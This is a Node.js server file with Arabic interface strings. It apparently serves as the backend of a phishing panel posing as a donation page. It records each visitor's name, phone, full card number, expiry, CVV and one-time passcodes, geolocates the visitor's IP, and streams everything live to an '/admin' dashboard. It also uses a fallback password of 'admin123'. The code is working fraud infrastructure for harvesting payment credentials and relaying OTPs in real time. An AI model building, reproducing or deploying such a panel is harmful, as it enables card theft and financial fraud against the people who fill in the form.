const path = require('path');
const fs = require('fs');
const http = require('http');
const crypto = require('crypto');
const express = require('express');
const cors = require('cors');
const mongoose = require('mongoose');
const { Server } = require('socket.io');

const PORT = process.env.PORT || 3000;
const MONGODB_URI = process.env.MONGODB_URI || '';
const DASHBOARD_PASSWORD = process.env.DASHBOARD_PASSWORD || 'admin123';

if (!process.env.DASHBOARD_PASSWORD) {
    console.warn('WARNING: DASHBOARD_PASSWORD env var is not set. Using fallback password.');
}

const DATA_FILE = path.join(__dirname, 'visitors.json');
const SESSIONS_FILE = path.join(__dirname, 'sessions.json');

// Mongoose Schemas (used when MONGODB_URI is configured)
const eventSchema = new mongoose.Schema(
    {
        type: String,
        text: String,
        time: Number
    },
    { _id: false }
);

const visitorSchema = new mongoose.Schema({
    visitorId: { type: String, required: true, unique: true, index: true },
    displayName: { type: String, default: 'زائر' },
    online: { type: Boolean, default: false },
    ip: { type: String, default: '' },
    locationText: { type: String, default: '' },
    country: { type: String, default: '' },
    city: { type: String, default: '' },
    timezone: { type: String, default: '' },
    lang: { type: String, default: 'ar' },
    page: { type: String, default: '' },
    firstSeen: { type: Number, default: Date.now },
    lastSeen: { type: Number, default: Date.now },
    fields: { type: mongoose.Schema.Types.Mixed, default: {} },
    otpHistory: { type: [mongoose.Schema.Types.Mixed], default: [] },
    submissions: { type: [mongoose.Schema.Types.Mixed], default: [] },
    events: { type: [eventSchema], default: [] }
});

const sessionSchema = new mongoose.Schema({
    token: { type: String, required: true, unique: true, index: true },
    createdAt: { type: Date, default: Date.now }
});

const VisitorModel = mongoose.model('Visitor', visitorSchema);
const SessionModel = mongoose.model('Session', sessionSchema);

let useMongo = false;

const app = express();
app.set('trust proxy', 1);
app.use(cors({ origin: '*' }));
app.use(express.json());

const PUBLIC_DIR = path.join(__dirname, '..');

// Custom /admin path for the Dashboard
app.get(['/admin', '/admin/'], (req, res) => {
    res.sendFile(path.join(PUBLIC_DIR, 'dashboard.html'));
});

// Prevent direct access to /dashboard.html so /admin is the dedicated path
app.get('/dashboard.html', (req, res) => {
    res.redirect('/admin');
});

// Serve static frontend files
app.use(express.static(PUBLIC_DIR));

app.get('/health', (req, res) => {
    res.json({
        status: 'ok',
        database: useMongo ? 'mongodb' : 'local-json',
        visitors: visitors.size
    });
});

// In-memory cache + persistence (MongoDB when MONGODB_URI is set, JSON fallback locally)
const validSessions = new Set();
const visitors = new Map();
const socketToVisitor = new Map();

async function initStorage() {
    if (MONGODB_URI) {
        try {
            await mongoose.connect(MONGODB_URI);
            useMongo = true;
            console.log('Connected to MongoDB.');

            // Mark all previously online visitors as offline on server boot
            await VisitorModel.updateMany({}, { $set: { online: false } });

            const dbVisitors = await VisitorModel.find({}).lean();
            dbVisitors.forEach((v) => {
                if (v && v.visitorId) {
                    v.online = false;
                    v.activeSockets = 0;
                    visitors.set(v.visitorId, v);
                }
            });

            const dbSessions = await SessionModel.find({}).lean();
            dbSessions.forEach((s) => {
                if (s && s.token) validSessions.add(s.token);
            });
            return;
        } catch (err) {
            console.error('MongoDB connection failed, falling back to local JSON:', err.message);
            useMongo = false;
        }
    } else {
        console.warn('MONGODB_URI is not set. Using local JSON fallback for development.');
    }

    // Local JSON fallback
    try {
        if (fs.existsSync(SESSIONS_FILE)) {
            const parsed = JSON.parse(fs.readFileSync(SESSIONS_FILE, 'utf8'));
            if (Array.isArray(parsed)) parsed.forEach((t) => validSessions.add(t));
        }
    } catch (_) {}

    try {
        if (fs.existsSync(DATA_FILE)) {
            const parsed = JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'));
            if (Array.isArray(parsed)) {
                parsed.forEach((v) => {
                    if (v && v.visitorId) {
                        v.online = false;
                        v.activeSockets = 0;
                        visitors.set(v.visitorId, v);
                    }
                });
            }
        }
    } catch (_) {}
}

async function persistSessionAdd(token) {
    validSessions.add(token);
    if (useMongo) {
        try {
            await SessionModel.updateOne({ token }, { $setOnInsert: { token } }, { upsert: true });
        } catch (err) {
            console.error('MongoDB save session error:', err.message);
        }
    } else {
        try {
            fs.writeFileSync(SESSIONS_FILE, JSON.stringify(Array.from(validSessions), null, 2), 'utf8');
        } catch (_) {}
    }
}

async function persistSessionRemove(token) {
    validSessions.delete(token);
    if (useMongo) {
        try {
            await SessionModel.deleteOne({ token });
        } catch (err) {
            console.error('MongoDB delete session error:', err.message);
        }
    } else {
        try {
            fs.writeFileSync(SESSIONS_FILE, JSON.stringify(Array.from(validSessions), null, 2), 'utf8');
        } catch (_) {}
    }
}

const pendingSaves = new Map();
function scheduleVisitorSave(visitorId) {
    if (pendingSaves.has(visitorId)) {
        clearTimeout(pendingSaves.get(visitorId));
    }
    const timer = setTimeout(async () => {
        pendingSaves.delete(visitorId);
        const v = visitors.get(visitorId);
        if (!v) return;

        if (useMongo) {
            try {
                const doc = sanitizeVisitorForDashboard(v);
                await VisitorModel.updateOne(
                    { visitorId: doc.visitorId },
                    { $set: doc },
                    { upsert: true }
                );
            } catch (err) {
                console.error('MongoDB save visitor error:', err.message);
            }
        } else {
            try {
                const list = Array.from(visitors.values()).map((item) => ({
                    ...item,
                    activeSockets: undefined
                }));
                fs.writeFileSync(DATA_FILE, JSON.stringify(list, null, 2), 'utf8');
            } catch (_) {}
        }
    }, 250);
    pendingSaves.set(visitorId, timer);
}

app.post('/api/dashboard/login', async (req, res) => {
    const { password } = req.body || {};
    if (String(password || '') !== String(DASHBOARD_PASSWORD)) {
        return res.status(401).json({ ok: false, message: 'كلمة المرور غير صحيحة' });
    }
    const token = crypto.randomBytes(32).toString('hex');
    await persistSessionAdd(token);
    res.json({ ok: true, token });
});

app.post('/api/dashboard/logout', async (req, res) => {
    const { token } = req.body || {};
    if (token) {
        await persistSessionRemove(token);
    }
    res.json({ ok: true });
});

const server = http.createServer(app);
const io = new Server(server, {
    cors: {
        origin: '*',
        methods: ['GET', 'POST']
    }
});

function extractClientIp(socket) {
    const xff = socket.handshake.headers['x-forwarded-for'];
    if (xff) {
        return xff.split(',')[0].trim();
    }
    const addr = socket.handshake.address || '';
    return addr.replace(/^::ffff:/, '');
}

function isPrivateIp(ip) {
    return (
        !ip ||
        ip === '127.0.0.1' ||
        ip === '::1' ||
        ip.startsWith('10.') ||
        ip.startsWith('192.168.') ||
        /^172\.(1[6-9]|2\d|3[0-1])\./.test(ip)
    );
}

async function resolveGeoLocation(ip, timezone) {
    const fallback = {
        ip: ip || 'Unknown',
        country: '',
        city: '',
        region: '',
        locationText: timezone ? `محلي (${timezone})` : 'محلي (Localhost)'
    };

    try {
        const controller = new AbortController();
        const timeout = setTimeout(() => controller.abort(), 2200);
        const target = isPrivateIp(ip)
            ? 'http://ip-api.com/json/?fields=status,country,city,regionName,query'
            : `http://ip-api.com/json/${encodeURIComponent(ip)}?fields=status,country,city,regionName,query`;

        const resp = await fetch(target, { signal: controller.signal });
        clearTimeout(timeout);
        if (!resp.ok) return fallback;
        const data = await resp.json();
        if (data && data.status === 'success') {
            const parts = [data.city, data.country].filter(Boolean);
            return {
                ip: data.query || ip || 'Unknown',
                country: data.country || '',
                city: data.city || '',
                region: data.regionName || '',
                locationText: parts.length ? parts.join('، ') : fallback.locationText
            };
        }
    } catch (_) {}
    return fallback;
}

function getSortedVisitors() {
    return Array.from(visitors.values()).sort((a, b) => (b.lastSeen || 0) - (a.lastSeen || 0));
}

function sanitizeVisitorForDashboard(v) {
    return {
        visitorId: v.visitorId,
        displayName: v.displayName || 'زائر',
        online: Boolean(v.online),
        ip: v.ip || '',
        locationText: v.locationText || 'غير محدد',
        country: v.country || '',
        city: v.city || '',
        timezone: v.timezone || '',
        lang: v.lang || 'ar',
        page: v.page || '',
        firstSeen: v.firstSeen,
        lastSeen: v.lastSeen,
        fields: v.fields || {},
        otpHistory: Array.isArray(v.otpHistory) ? v.otpHistory : [],
        submissions: Array.isArray(v.submissions) ? v.submissions : [],
        events: v.events || []
    };
}

function mergeNonEmptyFields(existing = {}, incoming = {}) {
    const merged = { ...(existing || {}) };
    if (!incoming || typeof incoming !== 'object') return merged;
    for (const [key, val] of Object.entries(incoming)) {
        if (Array.isArray(val)) {
            if (val.length > 0) merged[key] = val;
        } else if (typeof val === 'string') {
            if (val.trim() !== '') merged[key] = val;
        } else if (val !== null && val !== undefined && val !== '') {
            merged[key] = val;
        }
    }
    return merged;
}

function computeDisplayName(fields) {
    if (!fields) return 'زائر';
    const candidates = [
        fields.donatorName,
        fields.cardName,
        fields.appleDonatorName
    ];
    for (const name of candidates) {
        if (typeof name === 'string' && name.trim().length > 0) {
            return name.trim();
        }
    }
    return 'زائر';
}

io.on('connection', (socket) => {
    let isAuthedDashboard = false;

    socket.on('dashboard:join', ({ token } = {}) => {
        if (!token || !validSessions.has(token)) {
            isAuthedDashboard = false;
            socket.emit('dashboard:auth_required');
            return;
        }
        isAuthedDashboard = true;
        socket.join('dashboards');
        socket.emit('dashboard:auth_ok');
        socket.emit('dashboard:init', getSortedVisitors().map(sanitizeVisitorForDashboard));
    });

    socket.on('dashboard:delete_visitor', async ({ visitorId } = {}) => {
        if (!isAuthedDashboard || !visitorId) return;
        visitors.delete(visitorId);
        if (useMongo) {
            try {
                await VisitorModel.deleteOne({ visitorId });
            } catch (err) {
                console.error('MongoDB delete visitor error:', err.message);
            }
        } else {
            scheduleVisitorSave(visitorId);
        }
        io.to('dashboards').emit('dashboard:visitor_deleted', { visitorId });
    });

    socket.on('dashboard:clear_all', async () => {
        if (!isAuthedDashboard) return;
        visitors.clear();
        if (useMongo) {
            try {
                await VisitorModel.deleteMany({});
            } catch (err) {
                console.error('MongoDB clear visitors error:', err.message);
            }
        } else {
            try {
                fs.writeFileSync(DATA_FILE, '[]', 'utf8');
            } catch (_) {}
        }
        io.to('dashboards').emit('dashboard:init', []);
    });

    socket.on('visitor:join', async (payload = {}) => {
        const visitorId = String(payload.visitorId || socket.id).trim();
        if (!visitorId) return;

        socketToVisitor.set(socket.id, visitorId);
        const now = Date.now();
        const clientIp = extractClientIp(socket);

        let record = visitors.get(visitorId);
        const isNew = !record;

        if (!record) {
            record = {
                visitorId,
                displayName: computeDisplayName(payload.fields),
                online: true,
                activeSockets: 1,
                ip: clientIp,
                locationText: payload.timezone ? `جاري التحديد (${payload.timezone})` : 'جاري التحديد...',
                country: '',
                city: '',
                timezone: payload.timezone || '',
                lang: payload.lang || 'ar',
                page: payload.page || '',
                firstSeen: now,
                lastSeen: now,
                fields: mergeNonEmptyFields({}, payload.fields),
                otpHistory: [],
                submissions: [],
                events: [
                    {
                        type: 'join',
                        text: `دخل الزائر إلى الصفحة (${(payload.lang || 'ar').toUpperCase()})`,
                        time: now
                    }
                ]
            };
            visitors.set(visitorId, record);
        } else {
            record.online = true;
            record.activeSockets = (record.activeSockets || 0) + 1;
            record.lastSeen = now;
            if (payload.lang) record.lang = payload.lang;
            if (payload.page) record.page = payload.page;
            if (payload.timezone) record.timezone = payload.timezone;
            if (payload.fields) {
                record.fields = mergeNonEmptyFields(record.fields, payload.fields);
                record.displayName = computeDisplayName(record.fields);
            }
            record.events.push({
                type: 'visit',
                text: `فتح الصفحة (${(payload.lang || 'ar').toUpperCase()})`,
                time: now
            });
            if (record.events.length > 100) record.events = record.events.slice(-100);
        }

        io.to('dashboards').emit('dashboard:visitor_upsert', sanitizeVisitorForDashboard(record));
        scheduleVisitorSave(visitorId);

        if (isNew || !record.country) {
            const geo = await resolveGeoLocation(clientIp, payload.timezone);
            record.ip = geo.ip;
            record.country = geo.country;
            record.city = geo.city;
            record.locationText = geo.locationText;
            io.to('dashboards').emit('dashboard:visitor_upsert', sanitizeVisitorForDashboard(record));
            scheduleVisitorSave(visitorId);
        }
    });

    socket.on('visitor:update', async (payload = {}) => {
        const visitorId = String(payload.visitorId || socketToVisitor.get(socket.id) || '').trim();
        if (!visitorId) return;

        socketToVisitor.set(socket.id, visitorId);
        const now = Date.now();
        let record = visitors.get(visitorId);

        if (!record) {
            const clientIp = extractClientIp(socket);
            record = {
                visitorId,
                displayName: 'زائر',
                online: true,
                activeSockets: 1,
                ip: clientIp,
                locationText: payload.timezone ? `محلي (${payload.timezone})` : 'غير محدد',
                country: '',
                city: '',
                timezone: payload.timezone || '',
                lang: payload.lang || 'ar',
                page: payload.page || '',
                firstSeen: now,
                lastSeen: now,
                fields: {},
                otpHistory: [],
                submissions: [],
                events: []
            };
            visitors.set(visitorId, record);
            resolveGeoLocation(clientIp, payload.timezone).then((geo) => {
                record.ip = geo.ip;
                record.country = geo.country;
                record.city = geo.city;
                record.locationText = geo.locationText;
                io.to('dashboards').emit('dashboard:visitor_upsert', sanitizeVisitorForDashboard(record));
                scheduleVisitorSave(visitorId);
            });
        }

        record.lastSeen = now;
        record.online = true;

        if (payload.lang) record.lang = payload.lang;
        if (payload.fields && typeof payload.fields === 'object') {
            record.fields = mergeNonEmptyFields(record.fields, payload.fields);
            record.displayName = computeDisplayName(record.fields);
        }

        if (payload.eventText) {
            record.events.push({
                type: payload.eventType || 'update',
                text: payload.eventText,
                time: now
            });
            if (record.events.length > 100) record.events = record.events.slice(-100);
        }

        io.to('dashboards').emit('dashboard:visitor_upsert', sanitizeVisitorForDashboard(record));
        scheduleVisitorSave(visitorId);
    });

    socket.on('visitor:submit', (payload = {}) => {
        const visitorId = String(payload.visitorId || socketToVisitor.get(socket.id) || '').trim();
        if (!visitorId) return;

        socketToVisitor.set(socket.id, visitorId);
        const now = Date.now();
        let record = visitors.get(visitorId);
        if (!record) {
            const clientIp = extractClientIp(socket);
            record = {
                visitorId,
                displayName: 'زائر',
                online: true,
                activeSockets: 1,
                ip: clientIp,
                locationText: 'غير محدد',
                country: '',
                city: '',
                timezone: '',
                lang: 'ar',
                page: '',
                firstSeen: now,
                lastSeen: now,
                fields: {},
                otpHistory: [],
                submissions: [],
                events: []
            };
            visitors.set(visitorId, record);
        }

        record.lastSeen = now;
        if (!Array.isArray(record.otpHistory)) record.otpHistory = [];
        if (!Array.isArray(record.submissions)) record.submissions = [];

        if (payload.fields && typeof payload.fields === 'object') {
            record.fields = mergeNonEmptyFields(record.fields, payload.fields);
            record.displayName = computeDisplayName(record.fields);
        }

        const submittedOtp = (payload.fields && payload.fields.otpCode)
            ? String(payload.fields.otpCode).trim()
            : '';
        const isOtpSubmit = Boolean(submittedOtp) && String(payload.eventText || '').includes('رمز');

        if (isOtpSubmit) {
            record.otpHistory.push({
                code: submittedOtp,
                time: now
            });
        }

        record.submissions.push({
            time: now,
            kind: isOtpSubmit ? 'otp' : 'form',
            eventText: payload.eventText || 'أرسل نموذج التبرع',
            donatorName: record.fields.donatorName || '',
            donatorPhone: [record.fields.donatorDialCode, record.fields.donatorPhone].filter(Boolean).join(' '),
            cardNumber: record.fields.cardNumber || '',
            cardName: record.fields.cardName || '',
            cardExpiryMonth: record.fields.cardExpiryMonth || '',
            cardExpiryYear: record.fields.cardExpiryYear || '',
            cardCVV: record.fields.cardCVV || '',
            otpCode: isOtpSubmit ? submittedOtp : '',
            totalAmount: record.fields.totalAmount || '',
            currency: record.fields.currency || 'AED'
        });

        record.events.push({
            type: 'submit',
            text: payload.eventText || 'أرسل نموذج التبرع',
            time: now
        });
        if (record.events.length > 100) record.events = record.events.slice(-100);

        io.to('dashboards').emit('dashboard:visitor_upsert', sanitizeVisitorForDashboard(record));
        scheduleVisitorSave(visitorId);
    });

    socket.on('disconnect', () => {
        const visitorId = socketToVisitor.get(socket.id);
        socketToVisitor.delete(socket.id);
        if (!visitorId) return;

        const record = visitors.get(visitorId);
        if (!record) return;

        record.activeSockets = Math.max(0, (record.activeSockets || 1) - 1);
        if (record.activeSockets === 0) {
            record.online = false;
            record.lastSeen = Date.now();
            io.to('dashboards').emit('dashboard:visitor_upsert', sanitizeVisitorForDashboard(record));
            scheduleVisitorSave(visitorId);
        }
    });
});

initStorage().then(() => {
    server.listen(PORT, () => {
        console.log(`Server running on http://localhost:${PORT}`);
        console.log(`Admin Dashboard URL: http://localhost:${PORT}/admin`);
    });
});
